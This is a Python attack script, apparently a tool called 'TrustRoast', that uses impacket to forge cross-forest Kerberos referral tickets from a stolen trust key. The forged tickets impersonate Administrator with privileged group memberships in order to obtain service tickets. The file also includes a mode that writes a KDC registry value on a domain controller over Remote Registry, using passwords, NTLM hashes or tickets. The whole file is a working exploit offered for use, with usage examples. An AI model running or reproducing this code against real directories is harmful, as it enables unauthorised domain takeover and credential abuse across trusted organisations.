#!/usr/bin/env python3
import argparse
import sys
import socket
import warnings
import subprocess
import tempfile
import os
from datetime import datetime, timezone

warnings.filterwarnings("ignore")

from impacket.krb5 import constants
from impacket.krb5.types import Principal, KerberosTime
from impacket.krb5.asn1 import AP_REQ, AS_REP, TGS_REQ, TGS_REP, KRB_ERROR, \
    seq_set, seq_set_iter, Authenticator, EncTGSRepPart
from impacket.krb5.crypto import Key, _enctype_table
from impacket.krb5.ccache import CCache
from impacket.smbconnection import SMBConnection
from impacket.dcerpc.v5 import transport, rrp
from impacket.dcerpc.v5.dtypes import NULL
from pyasn1.type.univ import noValue
from pyasn1.codec.der import decoder, encoder
import random


def extend_trust_latency(dc_ip, domain, username, password=None, hashes=None, 
                         aes_key=None, ccache_file=None, latency_value=43200):
    REG_KEY_PATH = "System\\CurrentControlSet\\Services\\Kdc"
    REG_VALUE_NAME = "AllowedReplicationLatency"
    
    print(f"[*] Connecting to {dc_ip} for registry modification...")
    
    # SMB 연결 설정
    try:
        smb_conn = SMBConnection(dc_ip, dc_ip, timeout=10)
        
        if ccache_file:
            # Kerberos 인증 (ccache 사용)
            os.environ['KRB5CCNAME'] = ccache_file
            smb_conn.kerberosLogin(username, '', domain, '', '', None, None, True)
        elif aes_key:
            smb_conn.kerberosLogin(username, password or '', domain, '', '', aes_key)
        elif hashes:
            lm_hash, nt_hash = '', ''
            if ':' in hashes:
                lm_hash, nt_hash = hashes.split(':')
            else:
                nt_hash = hashes
            smb_conn.login(username, '', domain, lm_hash, nt_hash)
        else:
            smb_conn.login(username, password, domain)
            
        print(f"[+] SMB connection established as {domain}\\{username}")
        
    except Exception as e:
        raise Exception(f"SMB connection failed: {e}")
    
    # Remote Registry 서비스 연결
    try:
        rpctransport = transport.SMBTransport(dc_ip, filename=r'\winreg', smb_connection=smb_conn)
        dce = rpctransport.get_dce_rpc()
        dce.connect()
        dce.bind(rrp.MSRPC_UUID_RRP)
        print("[+] Connected to Remote Registry service")
        
    except Exception as e:
        smb_conn.close()
        raise Exception(f"Failed to connect to Remote Registry: {e}")
    
    try:
        # HKLM 열기
        ans = rrp.hOpenLocalMachine(dce)
        hklm_handle = ans['phKey']
        
        # Kdc 키 열기 (쓰기 권한으로)
        try:
            ans = rrp.hBaseRegOpenKey(
                dce, hklm_handle, REG_KEY_PATH,
                samDesired=rrp.KEY_SET_VALUE | rrp.KEY_QUERY_VALUE
            )
            key_handle = ans['phkResult']
            print(f"[+] Opened registry key: HKLM\\{REG_KEY_PATH}")
            
        except Exception as e:
            if "ERROR_ACCESS_DENIED" in str(e) or "0x5" in str(e):
                raise Exception("Access denied - insufficient privileges to write registry")
            raise Exception(f"Failed to open registry key: {e}")
        
        # 기존 값 확인
        try:
            ans = rrp.hBaseRegQueryValue(dce, key_handle, REG_VALUE_NAME)
            old_value = ans[1]
            print(f"[*] Current {REG_VALUE_NAME} value: {old_value}")
        except:
            print(f"[*] {REG_VALUE_NAME} does not exist, will create")
            old_value = None
        
        # 값 설정 (REG_DWORD)
        rrp.hBaseRegSetValue(
            dce, key_handle, REG_VALUE_NAME,
            rrp.REG_DWORD, latency_value
        )
        
        print(f"[+] Set {REG_VALUE_NAME} = {latency_value} (0x{latency_value:08x})")
        print(f"[+] This extends Kerberos timestamp tolerance to {latency_value} minutes ({latency_value//60} hours)")
        
        # 핸들 정리
        rrp.hBaseRegCloseKey(dce, key_handle)
        rrp.hBaseRegCloseKey(dce, hklm_handle)
        
        return True
        
    except Exception as e:
        raise Exception(f"Registry operation failed: {e}")
        
    finally:
        dce.disconnect()
        smb_conn.close()


def create_referral_tgt_via_ticketer(domain, domain_sids, user, user_id, groups,
                                      target_domain, rc4_key, aes_key=None):
    """Use impacket-ticketer to create referral TGT"""
    with tempfile.TemporaryDirectory() as tmpdir:
        ccache_path = os.path.join(tmpdir, "referral.ccache")

        cmd = [
            "impacket-ticketer",
            "-domain-sid", domain_sids,
            "-domain", domain,
            "-spn", f"krbtgt/{target_domain.upper()}",
            "-user-id", str(user_id),
            "-groups", groups,
        ]

        if aes_key:
            cmd.extend(["-aesKey", aes_key])
        else:
            cmd.extend(["-nthash", rc4_key])

        cmd.append(user)

        result = subprocess.run(cmd, capture_output=True, text=True, cwd=tmpdir)

        if result.returncode != 0:
            raise Exception(f"ticketer failed: {result.stderr}")

        ccache_file = os.path.join(tmpdir, f"{user}.ccache")
        if not os.path.exists(ccache_file):
            raise Exception(f"ccache not created: {result.stdout}\n{result.stderr}")

        ccache = CCache.loadFile(ccache_file)

        for cred in ccache.credentials:
            tgt_data = cred.toTGT()

            session_key_type = int(cred['key']['keytype'])
            session_key_data = bytes(cred['key']['keyvalue'])

            cipher = _enctype_table[session_key_type]
            session_key = Key(session_key_type, session_key_data)

            client = ccache.principal
            client_name = client.components[0]['data'].decode('utf-8')
            client_realm = client.realm['data'].decode('utf-8')

            return {
                'tgt': tgt_data['KDC_REP'],
                'cipher': cipher,
                'session_key': session_key,
                'client_name': client_name,
                'client_realm': client_realm
            }

    return None


def build_tgs_req(tgt_info, target_spn, target_realm):
    """Build TGS-REQ using referral TGT"""
    tgs_req = TGS_REQ()
    tgs_req['pvno'] = 5
    tgs_req['msg-type'] = int(constants.ApplicationTagNumbers.TGS_REQ.value)

    req_body = tgs_req['req-body']

    opts = [
        constants.KDCOptions.forwardable.value,
        constants.KDCOptions.renewable.value,
        constants.KDCOptions.canonicalize.value,
    ]
    req_body['kdc-options'] = constants.encodeFlags(opts)

    req_body['realm'] = target_realm.upper()

    spn_parts = target_spn.split('/')
    spn_principal = Principal(target_spn, type=constants.PrincipalNameType.NT_SRV_INST.value)
    seq_set(req_body, 'sname', spn_principal.components_to_asn1)

    req_body['till'] = KerberosTime.to_asn1(datetime(2037, 12, 31, 23, 59, 59))
    req_body['nonce'] = random.randint(0, 0xffffffff)

    seq_set_iter(req_body, 'etype', (
        int(constants.EncryptionTypes.aes256_cts_hmac_sha1_96.value),
        int(constants.EncryptionTypes.aes128_cts_hmac_sha1_96.value),
        int(constants.EncryptionTypes.rc4_hmac.value),
    ))

    ap_req = build_ap_req(tgt_info)

    tgs_req['padata'] = noValue
    tgs_req['padata'][0] = noValue
    tgs_req['padata'][0]['padata-type'] = int(constants.PreAuthenticationDataTypes.PA_TGS_REQ.value)
    tgs_req['padata'][0]['padata-value'] = encoder.encode(ap_req)

    return encoder.encode(tgs_req)


def build_ap_req(tgt_info):
    """Build AP-REQ with referral TGT"""
    ap_req = AP_REQ()
    ap_req['pvno'] = 5
    ap_req['msg-type'] = int(constants.ApplicationTagNumbers.AP_REQ.value)
    ap_req['ap-options'] = constants.encodeFlags([])

    decoded_tgt = decoder.decode(tgt_info['tgt'], asn1Spec=AS_REP())[0]

    ap_req['ticket'] = noValue
    ap_req['ticket']['tkt-vno'] = decoded_tgt['ticket']['tkt-vno']
    ap_req['ticket']['realm'] = decoded_tgt['ticket']['realm']
    ap_req['ticket']['sname'] = decoded_tgt['ticket']['sname']
    ap_req['ticket']['enc-part'] = decoded_tgt['ticket']['enc-part']

    now = datetime.now(timezone.utc)
    authenticator = Authenticator()
    authenticator['authenticator-vno'] = 5
    authenticator['crealm'] = tgt_info['client_realm']

    client_principal = Principal(tgt_info['client_name'],
                                  type=constants.PrincipalNameType.NT_PRINCIPAL.value)
    seq_set(authenticator, 'cname', client_principal.components_to_asn1)

    authenticator['cusec'] = now.microsecond
    authenticator['ctime'] = KerberosTime.to_asn1(now)

    encoded_auth = encoder.encode(authenticator)
    encrypted_auth = tgt_info['cipher'].encrypt(
        tgt_info['session_key'], 7, encoded_auth, None
    )

    ap_req['authenticator'] = noValue
    ap_req['authenticator']['etype'] = tgt_info['session_key'].enctype
    ap_req['authenticator']['cipher'] = encrypted_auth

    return ap_req


def send_tgs_req(dc_ip, tgs_req_data):
    """Send TGS-REQ to KDC"""
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(10)

    try:
        sock.connect((dc_ip, 88))

        length = len(tgs_req_data)
        sock.send(length.to_bytes(4, 'big') + tgs_req_data)

        len_bytes = sock.recv(4)
        if len(len_bytes) < 4:
            raise Exception(f"Failed to receive response length, got {len(len_bytes)} bytes")

        response_len = int.from_bytes(len_bytes, 'big')

        response = b''
        while len(response) < response_len:
            chunk = sock.recv(response_len - len(response))
            if not chunk:
                break
            response += chunk

        if len(response) != response_len:
            raise Exception(f"Incomplete response: expected {response_len}, got {len(response)}")

        return response
    except socket.timeout:
        raise Exception("Connection timed out")
    except socket.error as e:
        raise Exception(f"Socket error: {e}")
    finally:
        sock.close()


def parse_tgs_rep(response, tgt_info):
    """Parse TGS-REP and extract service ticket"""
    if not response:
        raise Exception("Empty response")

    try:
        krb_error = decoder.decode(response, asn1Spec=KRB_ERROR())[0]
        error_code = int(krb_error['error-code'])
        error_names = {
            6: "KDC_ERR_C_PRINCIPAL_UNKNOWN",
            7: "KDC_ERR_S_PRINCIPAL_UNKNOWN",
            12: "KDC_ERR_POLICY",
            13: "KDC_ERR_BADOPTION",
            24: "KDC_ERR_PREAUTH_FAILED",
            25: "KDC_ERR_PREAUTH_REQUIRED",
            31: "KRB_AP_ERR_REPEAT",
            32: "KRB_AP_ERR_NOT_US",
            33: "KRB_AP_ERR_BADMATCH",
            34: "KRB_AP_ERR_SKEW",
            37: "KRB_AP_ERR_MODIFIED",
            68: "KDC_ERR_WRONG_REALM",
        }
        error_name = error_names.get(error_code, f"Error {error_code}")
        raise Exception(f"KRB-ERROR {error_code} ({error_name})")
    except Exception as e:
        if "KRB-ERROR" in str(e):
            raise e

    try:
        tgs_rep = decoder.decode(response, asn1Spec=TGS_REP())[0]

        enc_part = tgs_rep['enc-part']
        cipher_data = bytes(enc_part['cipher'])

        decrypted = tgt_info['cipher'].decrypt(
            tgt_info['session_key'], 8, cipher_data
        )

        enc_tgs_rep = decoder.decode(decrypted, asn1Spec=EncTGSRepPart())[0]

        new_key_type = int(enc_tgs_rep['key']['keytype'])
        new_key_data = bytes(enc_tgs_rep['key']['keyvalue'])

        return {
            'response': response,
            'tgs_rep': tgs_rep,
            'ticket': tgs_rep['ticket'],
            'session_key_type': new_key_type,
            'session_key': new_key_data
        }
    except Exception as e:
        raise Exception(f"Failed to parse TGS-REP: {e}\nResponse (first 50 bytes): {response[:50].hex()}")


def save_ccache(tgt_info, st_info, output_file):
    """Save service ticket to ccache"""
    ccache = CCache()

    old_session_key = tgt_info['session_key']
    new_session_key = Key(st_info['session_key_type'], st_info['session_key'])

    ccache.fromTGS(st_info['response'], old_session_key, new_session_key)
    ccache.saveFile(output_file)


def main():
    parser = argparse.ArgumentParser(
        description="TrustRoast - Cross-Forest Privilege Delegation Attack",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  # Standard cross-forest attack
  %(prog)s -target contoso.com -sids S-1-5-21-... -domain korea.com -spn cifs/dc.korea.com -dc-ip 10.0.0.1 -rc4 HASH

  # Extend trust latency before attack (requires admin access)
  %(prog)s --extend-trust -dc-ip 10.0.0.1 -domain korea.com -auth-user admin -auth-pass Password123

  # Extend trust using existing ccache
  %(prog)s --extend-trust -dc-ip 10.0.0.1 -domain korea.com -auth-user admin -k -ccache admin.ccache
        """
    )

    # 기존 공격 옵션
    attack_group = parser.add_argument_group('Attack Options')
    attack_group.add_argument("-target",
                        help="Foreign domain that has trust relationship with current domain (e.g., contoso.com)")
    attack_group.add_argument("-sids",
                        help="Foreign domain SID (e.g., S-1-5-21-1234567890-1234567890-1234567890)")
    attack_group.add_argument("-user", default="Administrator",
                        help="Foreign domain user to impersonate (default: Administrator)")
    attack_group.add_argument("-user-id", dest="user_id", type=int, default=500,
                        help="User RID in foreign domain (default: 500)")
    attack_group.add_argument("-groups", default="512,513,518,519,520",
                        help="Group RIDs to include in PAC (default: 512,513,518,519,520)")
    attack_group.add_argument("-spn",
                        help="Service ticket to request (e.g., cifs/dc.korea.com)")

    # 공통 옵션
    common_group = parser.add_argument_group('Common Options')
    common_group.add_argument("-domain", required=True,
                        help="Current domain to attack (e.g., korea.com)")
    common_group.add_argument("-dc-ip", dest="dc_ip", required=True,
                        help="Current domain DC IP address")

    # Trust Key 옵션 (공격용)
    key_group = parser.add_argument_group('Trust Key Options (for attack)')
    key_group.add_argument("-rc4",
                        help="Trust key RC4/NT hash")
    key_group.add_argument("-aes",
                        help="Trust key AES256 (preferred)")

    # Extend Trust 옵션
    extend_group = parser.add_argument_group('Extend Trust Options')
    extend_group.add_argument("--extend-trust", action="store_true",
                        help="Extend Kerberos timestamp tolerance via registry modification")
    extend_group.add_argument("-latency", type=int, default=43200,
                        help="AllowedReplicationLatency value in minutes (default: 43200 = 30 days)")
    extend_group.add_argument("-auth-user", dest="auth_user",
                        help="Username for registry authentication")
    extend_group.add_argument("-auth-pass", dest="auth_pass",
                        help="Password for registry authentication")
    extend_group.add_argument("-auth-hashes", dest="auth_hashes",
                        help="NTLM hashes for registry authentication (LM:NT or just NT)")
    extend_group.add_argument("-auth-aes", dest="auth_aes",
                        help="AES key for registry authentication")
    extend_group.add_argument("-k", action="store_true",
                        help="Use Kerberos authentication")
    extend_group.add_argument("-ccache",
                        help="ccache file for Kerberos authentication")

    args = parser.parse_args()

    # --extend-trust 모드
    if args.extend_trust:
        if not args.auth_user:
            print("[-] --extend-trust requires -auth-user")
            sys.exit(1)
            
        if not any([args.auth_pass, args.auth_hashes, args.auth_aes, args.k]):
            print("[-] --extend-trust requires authentication: -auth-pass, -auth-hashes, -auth-aes, or -k with -ccache")
            sys.exit(1)
        
        try:
            extend_trust_latency(
                dc_ip=args.dc_ip,
                domain=args.domain,
                username=args.auth_user,
                password=args.auth_pass,
                hashes=args.auth_hashes,
                aes_key=args.auth_aes,
                ccache_file=args.ccache if args.k else None,
                latency_value=args.latency
            )
            print("[+] Trust latency extended successfully")
            print("[*] Note: KDC service may need restart for changes to take effect")
            
        except Exception as e:
            print(f"[-] Failed to extend trust latency: {e}")
            sys.exit(1)
            
        sys.exit(0)

    # 기존 공격 모드
    if not all([args.target, args.sids, args.spn]):
        print("[-] Attack mode requires: -target, -sids, -spn")
        sys.exit(1)

    if not args.rc4 and not args.aes:
        print("[-] Provide -rc4 or -aes trust key")
        sys.exit(1)

    spn_formatted = args.spn.replace("/", "_")
    output_file = f"{args.user}@{spn_formatted}@{args.domain.upper()}.ccache"

    print(f"[*] Creating referral TGT for {args.user}@{args.target}")

    try:
        tgt_info = create_referral_tgt_via_ticketer(
            domain=args.target,
            domain_sids=args.sids,
            user=args.user,
            user_id=args.user_id,
            groups=args.groups,
            target_domain=args.domain,
            rc4_key=args.rc4,
            aes_key=args.aes
        )
    except Exception as e:
        print(f"[-] Failed to create referral TGT: {e}")
        sys.exit(1)

    print(f"[+] Referral TGT created (krbtgt/{args.domain.upper()})")
    print(f"[*] Requesting service ticket for {args.spn}")

    try:
        tgs_req = build_tgs_req(tgt_info, args.spn, args.domain)

        for attempt in range(3):
            try:
                response = send_tgs_req(args.dc_ip, tgs_req)
                if response:
                    st_info = parse_tgs_rep(response, tgt_info)
                    break
                else:
                    if attempt < 2:
                        print(f"[*] Empty response, retrying ({attempt + 2}/3)...")
                        import time
                        time.sleep(1)
                        tgs_req = build_tgs_req(tgt_info, args.spn, args.domain)
                    else:
                        print("[-] Empty response from KDC after 3 attempts")
                        sys.exit(1)
            except Exception as e:
                if attempt < 2 and "Empty" not in str(e):
                    print(f"[*] Attempt {attempt + 1} failed: {e}, retrying...")
                    import time
                    time.sleep(1)
                    tgs_req = build_tgs_req(tgt_info, args.spn, args.domain)
                else:
                    raise
    except Exception as e:
        print(f"[-] Failed to get service ticket: {e}")
        sys.exit(1)

    print(f"[+] Service ticket obtained")

    save_ccache(tgt_info, st_info, output_file)
    print(f"[+] Saved to {output_file}")


if __name__ == "__main__":
    main()
